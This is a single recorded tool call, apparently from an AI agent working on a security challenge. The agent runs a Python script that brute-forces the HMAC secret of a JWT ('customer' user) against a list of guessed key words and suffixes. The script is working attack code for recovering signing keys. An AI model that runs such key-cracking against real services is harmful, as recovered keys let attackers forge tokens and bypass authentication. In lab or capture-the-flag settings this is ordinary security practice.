# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'EOF'\nimport hmac, hashlib, base64\njwt = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxMDAzMiwidXNlcl90eXBlIjoiY3VzdG9tZXIifQ.ubKxvL3U9FouYhgqbsNNfV7C6iaVCJ83foZ1bq8roEs'\nh,p,s = jwt.split('.')\nmsg = f'{h}.{p}'.encode()\nwant = s.encode()\n# all.txt exact + joined pairs of top secret words with common separators\nwords = ['your_secret_key','secret_key','super_secret_key','flask_secret_key','jwt_secret_key','trading_platform_key','secret','password','admin123','flag_key','flag','supersecretjwtkey','my_secret_key','this_is_a_secret_key','secret_key_123','test_secret_key','dev_secret_key','trading_secret_key','very_secret_key','supersecretkey123','secret12345','jwt_super_secret','secret_key_here','your_256_bit_secret_key','trading_platform_jwt_secret','admin_secret_key','customer_secret_key','jwt_secret','secure_key','auth_secret','auth_secret_key','token_secret','token_secret_key','flag_admin','super_admin_key','top_secret_key','ultra_secret_key','jwt_key_2024','key_123456','abc123def','qwerty12345','letmein12345','changeme12345','superman123','batman123','admin@123','P@ssw0rd123','iloveyou123','trustno1abc','sunshine2024','masterkey123','shadowhunter','michaeljackson','jennifer12345','1234567890abc','abcd1234efg','insecure_key','dev_key_2024','jwt_key_1234','s3cr3t_k3y_2024','keyboard_cat_2024']\nmods = ['', '1','123','!','@','#','2024','2025','_key','-key','key','_secret','_jwt','jwt','_123','12345']\nn=0\nfound=None\nfor w in words:\n    for m in mods:\n        k=(w+m).encode()\n        n+=1\n        if base64.urlsafe_b64encode(hmac.new(k,msg,hashlib.sha256).digest()).rstrip(b'=')==want:\n            found=k; break\n    if found: break\nprint('attempts',n,'found',found)\nEOF","timeout":120},"identifier":"jwt_key_targeted_brute"}
```

